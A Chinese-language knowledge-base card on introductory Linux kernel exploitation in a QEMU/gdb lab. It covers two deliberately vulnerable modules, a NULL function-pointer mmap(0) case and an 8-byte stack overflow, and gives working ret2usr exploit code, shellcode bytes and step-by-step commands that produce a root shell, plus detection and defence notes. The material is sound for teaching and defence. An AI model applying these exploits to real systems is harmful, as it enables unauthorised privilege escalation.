---
id: binary-pwn-kernel-linux-qemu-gdb-null-deref-stack-overflow-ret2usr-demo
title: x86_64 Linux 内核模块两例入门提权：NULL 函数指针 mmap(0)（sysctl vm.mmap_min_addr=0）与 8 字节栈溢出 ret2usr（关 CONFIG_CC_STACKPROTECTOR，swapgs+iretq 返回用户态）
type: scenario
domain: binary
path: binary/pwn/kernel
technique: linux-kernel-null-deref-stack-overflow-ret2usr-qemu-gdb
tags:
- kernel
- pwn
- linux
- null-dereference
- stack-overflow
- ret2usr
- commit-creds
- swapgs
- iretq
- qemu
- gdb
- x86_64
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1281
  verified_at: '2026-12-15T02:05:29+08:00'
  notes: 已对照原文与 6 张图片核对：null_dereference /proc/bug1 的 NULL 函数指针 mmap(0)+sysctl vm.mmap_min_addr=0、kallsyms commit_creds 0xffffffff81083420 / prepare_kernel_cred 0xffffffff81083610、stack_smashing 8 字节栈缓冲 + buf+32 覆盖返回地址、CONFIG_CC_STACKPROTECTOR panic、RIP 0x4242424242424242、trap_frame 与 swapgs; iretq、QEMU -s + gdb add-symbol-file 调试流程均与原文一致；原文 2.6.32.1 为测试内核版本，卡未写 affected_versions（正确）。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-linux-qemu-gdb-null-deref-stack-overflow-ret2usr-demo/
draft: false
kb_aliases:
- null_dereference
- stack_smashing
- mmap_min_addr 0
- swapgs iretq 返回用户态
- CONFIG_CC_STACKPROTECTOR
- add-symbol-file 内核模块
- /proc/bug1 /proc/bug2
- 内核 pwn 入门
---

## 一句话结论

x86_64 Linux 内核模块入门可用两条最小提权链（qemu-system-x86_64 + gdb 调试）：① 模块在 `/proc` 写入处理里调用为 NULL 的全局函数指针，普通用户先 `mmap(0, 4096, RWX, MAP_FIXED|...)` 放 `commit_creds(prepare_kernel_cred(0))` shellcode（默认 `mmap_min_addr=4096` 时需 `sysctl -w vm.mmap_min_addr=0`），写 `/proc/bug1` 即在内核态执行 0 页 shellcode（ret2usr）；② 处理函数 `char localbuf[8]; memcpy(localbuf, buf, len)` 无长度校验，48 字节串在 `buf+32` 覆盖返回地址到用户态 `payload()`，其内 `commit_creds(prepare_kernel_cred(0))` 后 `swapgs; mov rsp, <trap_frame>; iretq` 用保存的 user_cs/rflags/sp/ss 返回用户态 `get_shell()`；内核开了 `CONFIG_CC_STACKPROTECTOR` 时栈溢出会 panic，需先注释该项重编内核。

## 原理

- **NULL 函数指针（demo1）**：模块 `null_dereference` 创建 `/proc/bug1`（0666），`bug1_write` 直接 `my_funptr()`（未赋值即 NULL）；`mmap(0,4096,PROT_READ|WRITE|EXEC, MAP_FIXED|MAP_PRIVATE|MAP_ANONYMOUS,-1,0)` + `memcpy(0, payload, ...)` 把 0 页映射成可执行用户页 —— 内核 ring0 调 `call 0x0` 落在用户页，执行 `xor %rax,%rax; call prepare_kernel_cred; call commit_creds; ret`（或 `xor %rdi,%rdi; ...`）把当前进程提成 root，返回后 `system("/bin/sh")`。QEMU 默认 CPU 不带 SMEP，所以能执行用户页。
- **mmap_min_addr 缓解**：2.6.32 起内核有 `vm.mmap_min_addr=4096`，普通用户 mmap 0 地址直接失败（原文先 segfault）；`sysctl -w vm.mmap_min_addr="0"` 后方可映射（另一路是把指针指向 0x10000，见关联卡）。
- **8 字节栈缓冲溢出（demo2）**：`bug2_write` 用 `char localbuf[8]; memcpy(localbuf, buf, len)` 无长度检查；用户侧 `char buf[48]; memset(buf,'A',48); *((void**)(buf+32)) = 0x4242...` 覆盖到返回地址（原文实测 RIP=0x4242424242424242）。
- **canary 处理**：带 `CONFIG_CC_STACKPROTECTOR` 时先触发 `stack-protector: Kernel stack is corrupted` + `__stack_chk_fail` panic（原文截图）；教学环境直接注释 .config 里 `CONFIG_CC_STACKPROTECTOR` 重新编译内核（并重编 .ko）后 RIP 可控。
- **ret2usr + swapgs/iretq 返回（64 位要点）**：溢出后返回地址指向用户态 `payload()`：调 `(*cc)((*pkc)(0))` 提权，然后 `swapgs; mov rsp, addr; iretq`——`swapgs` 恢复用户 GS（32 位教程不需要），`iretq` 从用户栈上 `struct trap_frame {user_rip, cs, rflags, sp, ss}`（`__attribute__((packed))`）弹回用户态 `get_shell()` 执行 `system("/bin/sh")`；状态用内联 asm 保存（`mov user_cs, cs; mov user_ss, ss; mov user_sp, rsp; pushf; pop user_rflags`），`tf.user_sp = user_sp - 0x1000`（原文加注释 why?）。
- **调试工作流**：`qemu-system-x86_64 -m 256M -kernel bzImage -initrd rootfs.img -append "root=/dev/ram rdinit=/sbin/init" -s` → `gdb vmlinux` → `target remote :1234`；NULL deref：`b *0x0` 命中 `per_cpu__irq_stack_union`；模块符号：`cat /sys/module/stack_smashing/sections/.text` 得基址（如 0xffffffffa0000000）→ `add-symbol-file ./stack_smashing.ko 0xffffffffa0000000` → `b bug2_write` / `b *0xffffffffa0000022`（ret 处）单步看 RIP。
- **地址获取**：`cat /proc/kallsyms | grep commit_creds`（0xffffffff81083420）与 `grep prepare_kernel_cred`（0xffffffff81083610），无 KASLR 或已知基址；shellcode 用 `gcc -nostdlib -Ttext=0` 汇编后 objdump 取字节。

## 触发条件

- 有 QEMU 内核环境（bzImage + busybox initrd）可加载漏洞模块，kernel 未开 SMEP（或已绕过）。
- demo1：模块调用 NULL（或用户可映射低地址）函数指针，`/proc` 文件 0666；可 `sysctl vm.mmap_min_addr=0`（root）或内核未设该缓解。
- demo2：模块在栈上拷贝用户长度（无 canary 或能绕过）；能注释 CONFIG_CC_STACKPROTECTOR 重编内核。
- `commit_creds`/`prepare_kernel_cred` 地址可从 `/proc/kallsyms`/vmlinux 获得。

## 利用步骤

1. 编译模块（`obj-m` Makefile 指向内核树）+ busybox rootfs（cpio newc）打包 poc/exp。
2. 启动：`qemu-system-x86_64 -m 256M -kernel bzImage -initrd rootfs.img -append "root=/dev/ram rdinit=/sbin/init" -s`；gdb `target remote :1234`。
3. demo1：`sysctl -w vm.mmap_min_addr=0`（或改指针到 0x10000）；mmap(0)+放 shellcode；`insmod null_dereference.ko`；`./usr/poc` 触发；`system("/bin/sh")` 后 `whoami`（图：uid 0）。
4. demo2：确认 canary 状态（checksec）；注释 CONFIG_CC_STACKPROTECTOR 重编内核后再 `insmod stack_smashing.ko`；gdb `add-symbol-file ... .text地址`、`b bug2_write`、`b *ret` 确认 buf+32 偏移与 RIP 可控；写 exp 保存 trap_frame、返回地址=&payload、payload 提权后 swapgs; iretq；`adduser john; su john; ./usr/exp_stack` 得 root shell。
5. 验证：`whoami` 显示 uid 0（busybox：unknown uid 0）。

## PoC

demo1 PoC/exp 核心（原文）：

```c
char payload[] = "\x48\x31\xc0\xe8\x08\x36\x08\x81\xe8\x13\x34\x08\x81\xc3"; // xor %rax,%rax; call prepare_kernel_cred; call commit_creds; ret
int main() {
    mmap(0, 4096, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_FIXED|MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    memcpy(0, payload, sizeof(payload));
    int fd = open("/proc/bug1", O_WRONLY);
    write(fd, "muhe", 4);
    system("/bin/sh");
}
```

demo2 exploit 核心（原文）：

```c
struct trap_frame { size_t user_rip, user_cs, user_rflags, user_sp, user_ss; } __attribute__((packed));
struct trap_frame tf;
size_t addr = &tf;
void get_shell(void){ system("/bin/sh"); }
void save_status(){
    __asm__("mov user_cs, cs; mov user_ss, ss; mov user_sp, rsp; pushf; pop user_rflags;");
    tf.user_rip = &get_shell; tf.user_cs = user_cs; tf.user_rflags = user_rflags;
    tf.user_sp = user_sp - 0x1000; tf.user_ss = user_ss;
}
size_t prepare_kernel_cred = 0xffffffff81083330, commit_creds = 0xffffffff81083140;
void payload(void){
    char* (*pkc)(int) = prepare_kernel_cred;
    void (*cc)(char*) = commit_creds;
    (*cc)((*pkc)(0));
    asm("swapgs; mov rsp, addr; iretq;");
}
int main(){ char buf[48]; memset(buf,0x41,48); *((void**)(buf+32)) = &payload;
    save_status(); int fd = open("/proc/bug2", O_WRONLY); write(fd, buf, sizeof(buf)); }
```

（原文 32 位→64 位移植要点：`iret`→`iretq`；64 位需要 `swapgs`；地址用 `/proc/kallsyms` 找。）

## 变体与关联

- 关联：[[binary-pwn-kernel-module-mmap-low-address-shellcode-ret2usr]]（同类 null_dereference 模块，但指针用 0x10000 绕开 mmap_min_addr、无需 sysctl）；[[binary-pwn-kernel-stack-leak-cr4-smep-smap-ret2usr]]（栈溢出+泄露 canary/KASLR+关 SMEP/SMAP 的进阶版）、[[binary-pwn-kernel-core-stack-overflow-rop]]、[[binary-pwn-kernel-hackme-module-stack-overflow-canary-kernel-rop]]、[[binary-pwn-kernel-kpti-bypass-swapgs-restore-trampoline]]（KPTI 开启时改用 trampoline）、[[binary-pwn-kernel-smep-bypass-kernel-rop-commit-creds]]。
- 变体：无 SMEP 时可直接 ret2usr 到用户函数（本文）；有 SMEP 用 CR4 清位或纯内核 ROP；KPTI 开启时裸 swapgs;iretq 会失败，用 swapgs_restore_regs_and_return_to_usermode 等 trampoline；canary 保留时用栈泄露再绕过（不是本入门 demo 的路线）。
- 边界：`vm.mmap_min_addr=0` 需要 root 且现代发行版未必允许；SMEP/KPTI/CFI 会破坏 ret2usr；`prepare_kernel_cred`/`commit_creds` 地址随内核版本与 KASLR 变。

## 检测与防御

- 系统侧：保持 `mmap_min_addr` 非 0、开启 SMEP/SMAP/KPTI；内核模块不允许无校验长度拷贝（copy_from_user 用 min 限制）。
- 检测：内核 panic/oops 里 RIP 落在用户地址（0x0 或低地址）或 `stack-protector: Kernel stack is corrupted`；运行时 `commit_creds(prepare_kernel_cred(...))` 调用者不在内核模块符号范围；sysctl `vm.mmap_min_addr` 被改 0。
- 调试侧：复现时 `cat /sys/module/<mod>/sections/.text` 配 `add-symbol-file`，`b *ret` 确认覆盖偏移；`b *0x0` 验证 null 指针路径。
